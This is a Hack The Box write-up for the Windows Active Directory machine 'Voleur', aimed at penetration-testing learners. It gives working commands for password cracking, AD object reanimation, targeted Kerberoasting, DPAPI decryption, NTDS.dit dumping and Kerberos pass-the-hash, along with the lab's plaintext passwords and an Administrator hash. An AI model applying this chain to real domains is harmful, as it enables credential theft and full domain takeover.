# HTB: Voleur

**Difficulty:** Medium
**OS:** Windows (Active Directory, assumed-breach scenario)
**IP:** 10.129.232.130
**Domain:** voleur.htb
**DC Hostname:** DC.voleur.htb

## Synopsis

Voleur is a medium-difficulty Windows machine built around an assumed-breach
scenario: the attacker starts with low-privileged domain credentials. NTLM is
disabled domain-wide, so every authentication step goes through Kerberos. The
path moves through a password-protected spreadsheet on SMB, a targeted
Kerberoasting attack enabled by a WriteSPN ACL, AD object reanimation,
DPAPI credential decryption, and a pivot into a Linux subsystem running
alongside the DC — ending in an NTDS.dit extraction and Administrator access.

## Recon

### Nmap

```bash
nmap -p- --min-rate 1000 -T4 -sV -sC 10.129.232.130 -oA recon/nmap/full
```

Standard AD DC port set (DNS, Kerberos, LDAP, SMB, RPC, WinRM), plus one
unusual finding: port **2222** running what fingerprinted as OpenSSH on
Linux — on a box labeled "Windows." Nmap also flagged `clock-skew:
56m48s`, a strong hint that Kerberos time-sync discipline would matter
throughout.

Since NTLM is disabled, every tool has to target the DC by hostname, not
IP, and Kerberos tickets need a synced clock:

```bash
echo "10.129.232.130 DC.voleur.htb voleur.htb DC" | sudo tee -a /etc/hosts
sudo ntpdate -u 10.129.232.130
```

`/etc/krb5.conf`:

```ini
[libdefaults]
    rdns = false
    default_realm = VOLEUR.HTB

[realms]
    VOLEUR.HTB = {
        kdc = DC.voleur.htb
        admin_server = DC.voleur.htb
    }

[domain_realm]
    .voleur.htb = VOLEUR.HTB
    voleur.htb = VOLEUR.HTB
```

### Starting credentials

As stated in the box's briefing: `ryan.naylor / HollowOct31Nyt`.

```bash
nxc smb DC.voleur.htb -u ryan.naylor -p HollowOct31Nyt -k
```

## Foothold: SMB shares and the protected spreadsheet

```bash
nxc smb DC.voleur.htb -u ryan.naylor -p HollowOct31Nyt -k --shares
nxc smb DC.voleur.htb -u ryan.naylor -p HollowOct31Nyt -k -M spider_plus -o DOWNLOAD_FLAG=true
```

This pulled down several files from the IT share, including an
`Access_Review.xlsx` protected with a password. Extracted its hash and
cracked it offline:

```bash
office2john Access_Review.xlsx > access_review.hash
john --wordlist=rockyou.txt access_review.hash
```

Recovered password: `football1`. Decrypting the workbook revealed a
credential/role table for multiple service and user accounts — the key
piece of intel driving the rest of the chain.

## Deleted object reanimation

Enumerating group membership showed `svc_ldap` (one of the credentials
from the spreadsheet) belongs to a group called **Restore_Users**, which
BloodHound and raw LDAP both confirmed grants the right to view AD's
**Deleted Objects** container (via the Show Deleted Objects control,
OID `1.2.840.113556.1.4.417`) — a right `ryan.naylor` lacked, so the
same query returned zero results for him and a full tombstoned object
for `svc_ldap`.

```bash
ldapsearch -H ldap://DC.voleur.htb -Y GSSAPI -b "CN=Deleted Objects,DC=voleur,DC=htb" \
  -E "1.2.840.113556.1.4.417=true" "(objectClass=*)"
```

This surfaced a tombstoned user: **Todd Wolfe**.

Reanimating it requires clearing `isDeleted` and rewriting
`distinguishedName` back to its last known parent OU, over an
authenticated LDAP bind as `svc_ldap`:

```python
#!/usr/bin/env python3
from ldap3 import Server, Connection, SASL, KERBEROS, MODIFY_DELETE, MODIFY_REPLACE

server = Server('DC.voleur.htb')
conn = Connection(server, authentication=SASL, sasl_mechanism=KERBEROS)
conn.bind()

old_dn = 'CN=Todd Wolfe\\0ADEL:<tombstone-guid>,CN=Deleted Objects,DC=voleur,DC=htb'
new_dn = 'CN=Todd Wolfe,OU=Second-Line Support Technicians,DC=voleur,DC=htb'

conn.modify(
    old_dn,
    {
        'isDeleted': [(MODIFY_DELETE, [])],
        'distinguishedName': [(MODIFY_REPLACE, [new_dn])],
    },
    controls=[('1.2.840.113556.1.4.417', True, None)]
)
```

> **Note:** this box re-triggers an automated cleanup that silently
> re-deletes Todd Wolfe within minutes of reanimation. Any step depending
> on his live account needs the reanimation re-run immediately beforehand.

## Targeted Kerberoasting via WriteSPN

BloodHound (collected with `bloodhound-python`, Kerberos auth) showed
`svc_ldap` holds **WriteSPN** on `svc_winrm` — an account with no SPN of
its own, meaning it's normally immune to Kerberoasting. Writing a fake
SPN onto it opens that door:

```bash
bloodyAD --host DC.voleur.htb -d voleur.htb -u svc_ldap -p '<svc_ldap_password>' -k \
  set object svc_winrm servicePrincipalName -v 'HOST/fake'

impacket-GetUserSPNs voleur.htb/svc_ldap -k -dc-host DC.voleur.htb -request -outputfile svc_winrm.hash
john --wordlist=rockyou.txt svc_winrm.hash
```

Cracked: `AFireInsidedeOzarctica980219afi`. With that, a Kerberos-auth
WinRM session lands as `svc_winrm`:

```bash
impacket-getTGT voleur.htb/svc_winrm:AFireInsidedeOzarctica980219afi -dc-ip 10.129.232.130
export KRB5CCNAME=svc_winrm.ccache
evil-winrm -i DC.voleur.htb -r voleur.htb
```

`user.txt` captured from this shell.

> A parallel path exists: `Restore_Users` (svc_ldap's group) also holds
> **GenericWrite** on `Lacey.Miller`, enabling the same SPN-write trick.
> That hash was obtained but didn't crack against rockyou — a dead end
> not required for the intended chain. A direct `bloodyAD set password`
> attempt on the same account also failed: GenericWrite alone doesn't
> carry the distinct Reset-Password extended right AD requires.
> Shadow Credentials (`certipy shadow auto`) was ruled out too — this
> domain's KDC has no PKINIT/ADCS support at all.

## DPAPI: recovering jeremy.combs

The synopsis calls for decrypting "a DPAPI-protected credential blob...
with the user's password" — i.e., Todd Wolfe's. The natural assumption
(reanimate him, WinRM in, read his live profile) turned out to be the
wrong path: his live profile is locked down, and direct WinRM auth as
him consistently failed (`GSSAPI: Invalid token was supplied`),
regardless of clock sync or fresh tickets.

The actual intended source is an **archived copy of his profile**,
sitting on the IT SMB share, readable by anyone with his credentials
via `Second-Line Technicians` group membership:

```bash
impacket-smbclient voleur.htb/todd.wolfe@DC.voleur.htb -k -no-pass
> use IT
> cd Second-Line Support
> cd Archived Users
> cd todd.wolfe
```

Inside: `AppData\Roaming\Microsoft\Protect\<SID>\<masterkey-GUID>` and
`AppData\Roaming\Microsoft\Credentials\<blob>`. Downloaded both, then
decrypted offline with `impacket-dpapi`:

```bash
impacket-dpapi masterkey -file <masterkey-guid-file> -password '<todd_wolfe_password>' -sid <todd-wolfe-SID>
impacket-dpapi credential -file <credential-blob-file> -key <decrypted-masterkey-hex>
```

This revealed plaintext credentials for **jeremy.combs**.

## SSH pivot to the Linux subsystem

```bash
nxc smb DC.voleur.htb -u jeremy.combs -p '<password>' -k --shares
nxc smb DC.voleur.htb -u jeremy.combs -p '<password>' -k -M spider_plus -o DOWNLOAD_FLAG=true
```

This surfaced an OpenSSH private key (`id_rsa`, comment `svc_backup@DC`)
under `IT/Third-Line Support`. That port 2222 flagged during recon
wasn't infrastructure noise after all — it's a WSL/Linux subsystem
running alongside the DC, used for backup operations:

```bash
chmod 600 svc_backup_id_rsa
ssh -i svc_backup_id_rsa -p 2222 svc_backup@10.129.232.130
```

```bash
sudo -l
# (ALL : ALL) ALL
# (ALL) NOPASSWD: ALL
```

Full, unrestricted, passwordless sudo — effective root on the subsystem.

## NTDS extraction and Administrator

The Windows C: drive is mounted at `/mnt/c` from inside the Linux
subsystem. A pre-made backup set is sitting right there:

```bash
sudo su -
find / -iname "ntds.dit" 2>/dev/null
# /mnt/c/IT/Third-Line Support/Backups/Active Directory/ntds.dit
find / -iname SYSTEM -o -iname SECURITY 2>/dev/null | grep -v proc
# /mnt/c/IT/Third-Line Support/Backups/registry/SYSTEM
# /mnt/c/IT/Third-Line Support/Backups/registry/SECURITY
```

Pulled all three back to the attacking host and ran `secretsdump.py`
offline:

```bash
scp -P 2222 -i svc_backup_id_rsa svc_backup@10.129.232.130:/tmp/ntds_loot/* .
impacket-secretsdump -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
```

> **Gotcha:** running `secretsdump.py` from inside an unrelated pipx venv
> (in this case, `certipy-ad`'s bundled impacket) throws version-mismatch
> errors like `NTDSHashes.__init__() got an unexpected keyword argument
> 'localDomainSid'`. Fix is simply to use the impacket install that
> matches the script (the `impacket-secretsdump` entry point here), not
> a different tool's bundled copy.

Recovered:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e656e07c56d831611b577b160b259ad2:::
```


Since NTLM is disabled, this hash can't be used for a direct SMB
pass-the-hash — but Kerberos can still use an NT hash as an RC4-HMAC
key to mint a TGT:

```bash
impacket-getTGT voleur.htb/administrator -hashes aad3b435b51404eeaad3b435b51404ee:e656e07c56d831611b577b160b259ad2 -dc-ip 10.129.232.130
export KRB5CCNAME=administrator.ccache
evil-winrm -i DC.voleur.htb -r voleur.htb
```

`root.txt` captured from the Administrator's desktop.

## Summary of the chain

1. Low-priv creds → SMB share enum → cracked Excel password → credential table
2. svc_ldap's `Restore_Users` membership → reanimate deleted Todd Wolfe
3. svc_ldap's `WriteSPN` on svc_winrm → targeted Kerberoast → user.txt
4. Todd Wolfe's **archived** profile (not live) on SMB → DPAPI decrypt → jeremy.combs
5. jeremy.combs → SSH key for svc_backup → port 2222 (Linux subsystem) → full sudo
6. NTDS.dit/SYSTEM/SECURITY backups on disk → offline secretsdump → Administrator hash
7. Kerberos pass-the-hash (TGT via NT hash) → Administrator → root.txt

## Lessons learned

- In an NTLM-disabled domain, pass-the-hash still works — just at the
  Kerberos layer (NT hash as RC4 key for a TGT) instead of SMB/NTLM.
- "Doesn't match the labeled OS" (Linux SSH banner on a "Windows" box)
  is a signal to keep, not discard — it was the actual final pivot here.
- When a live-account approach to the right data keeps failing cleanly
  across every variable you can control, consider that the *intended*
  source might be an inactive/archived copy instead.

